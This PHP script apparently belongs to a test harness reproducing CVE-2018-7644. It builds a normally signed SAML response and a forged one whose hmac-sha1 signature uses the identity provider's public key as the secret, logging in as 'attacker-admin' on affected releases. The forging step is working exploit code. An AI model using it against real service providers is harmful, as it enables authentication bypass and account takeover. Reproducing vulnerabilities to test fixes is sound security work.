<?php
// Builds the two HTTP-Redirect query strings for CVE-2018-7644:
//  conforming.query : a SAMLResponse with the detached query signature RSA-SHA256 by the IdP key (accepted by both
//                     releases and by the Logger: a valid trusted detached signature covering the whole message).
//  attack.query     : the same message content but the attacker's NameID, no XML signature, and a detached signature
//                     with SigAlg=hmac-sha1 whose secret is the IdP PUBLIC key PEM (the key-confusion vector the
//                     advisory describes). The affected release's castKey() casts the public key to an HMAC secret
//                     and verifySignature() returns true; the fixed release refuses hmac-sha1.
// Only public data is written out (SAML XML + a signature); no private key leaves this script.
require '/sp/vendor/autoload.php';
use RobRichards\XMLSecLibs\XMLSecurityKey;
use SAML2\Utils;

$priv = file_get_contents('/keys/idp.key');
$certPem = file_get_contents('/keys/idp.crt');
$certDerB64 = preg_replace('/-----[^-]+-----|\s/','',$certPem);

$issuer = getenv('IDP_ISSUER');
$acs    = getenv('ACS_URL');
$relay  = 'msc-rs-relay';
$inResp = '_fixedInResponseTo0000000000000000';
$sigAlgRsa  = XMLSecurityKey::RSA_SHA256;                                   // http://www.w3.org/2001/04/xmldsig-more#rsa-sha256
$sigAlgHmac = 'http://www.w3.org/2000/09/xmldsig#hmac-sha1';

function respXml($issuer,$acs,$inResp,$nameid){
  $now=gmdate('Y-m-d\TH:i:s\Z'); $notAfter=gmdate('Y-m-d\TH:i:s\Z',time()+600);
  $rid='_r'.bin2hex(random_bytes(12)); $aid='_a'.bin2hex(random_bytes(12));
  return '<samlp:Response xmlns:samlp="urn:oasis:names:tc:SAML:2.0:protocol" xmlns:saml="urn:oasis:names:tc:SAML:2.0:assertion"'
    .' ID="'.$rid.'" Version="2.0" IssueInstant="'.$now.'" Destination="'.$acs.'" InResponseTo="'.$inResp.'">'
    .'<saml:Issuer>'.$issuer.'</saml:Issuer>'
    .'<samlp:Status><samlp:StatusCode Value="urn:oasis:names:tc:SAML:2.0:status:Success"/></samlp:Status>'
    .'<saml:Assertion ID="'.$aid.'" Version="2.0" IssueInstant="'.$now.'">'
    .'<saml:Issuer>'.$issuer.'</saml:Issuer>'
    .'<saml:Subject><saml:NameID Format="urn:oasis:names:tc:SAML:1.1:nameid-format:unspecified">'.$nameid.'</saml:NameID>'
    .'<saml:SubjectConfirmation Method="urn:oasis:names:tc:SAML:2.0:cm:bearer">'
    .'<saml:SubjectConfirmationData NotOnOrAfter="'.$notAfter.'" Recipient="'.$acs.'" InResponseTo="'.$inResp.'"/>'
    .'</saml:SubjectConfirmation></saml:Subject>'
    .'<saml:Conditions NotBefore="'.$now.'" NotOnOrAfter="'.$notAfter.'"><saml:AudienceRestriction>'
    .'<saml:Audience>'.getenv('SP_ENTITY').'</saml:Audience></saml:AudienceRestriction></saml:Conditions>'
    .'<saml:AuthnStatement AuthnInstant="'.$now.'"><saml:AuthnContext>'
    .'<saml:AuthnContextClassRef>urn:oasis:names:tc:SAML:2.0:ac:classes:Password</saml:AuthnContextClassRef>'
    .'</saml:AuthnContext></saml:AuthnStatement></saml:Assertion></samlp:Response>';
}

function build_query($xml,$relay,$sigAlg,$signerCb){
  $enc = rawurlencode(base64_encode(gzdeflate($xml)));
  $encRs = rawurlencode($relay);
  $encAlg = rawurlencode($sigAlg);
  $signed = 'SAMLResponse='.$enc.'&RelayState='.$encRs.'&SigAlg='.$encAlg;   // bytes that are signed (SAML Bindings 3.4.4.1)
  $sig = $signerCb($signed);
  return $signed.'&Signature='.rawurlencode(base64_encode($sig));
}

// conforming: detached RSA-SHA256 by the IdP private key
$rsaKey = new XMLSecurityKey(XMLSecurityKey::RSA_SHA256, array('type'=>'private'));
$rsaKey->loadKey($priv);
$confXml = respXml($issuer,$acs,$inResp,'rs-tester');
$conf = build_query($confXml,$relay,$sigAlgRsa, function($signed) use ($rsaKey){ return $rsaKey->signData($signed); });

// attack: detached hmac-sha1, secret = IdP public key PEM (exactly what castKey() produces on the affected release)
$pubKey = new XMLSecurityKey(XMLSecurityKey::RSA_SHA1, array('type'=>'public'));
$pubKey->loadKey($certPem, false, true);
$hmacKey = Utils::castKey($pubKey, $sigAlgHmac);            // RSA public key -> HMAC secret (the vulnerability)
$atkXml = respXml($issuer,$acs,$inResp,'attacker-admin');
$atk = build_query($atkXml,$relay,$sigAlgHmac, function($signed) use ($hmacKey){ return $hmacKey->signData($signed); });

file_put_contents('/out/conforming.query', $conf);
file_put_contents('/out/attack.query', $atk);
file_put_contents('/out/idp_cert_b64.txt', $certDerB64);
echo "conforming NameID=rs-tester  attack NameID=attacker-admin\n";
echo "cert_der_b64_len=".strlen($certDerB64)."\n";
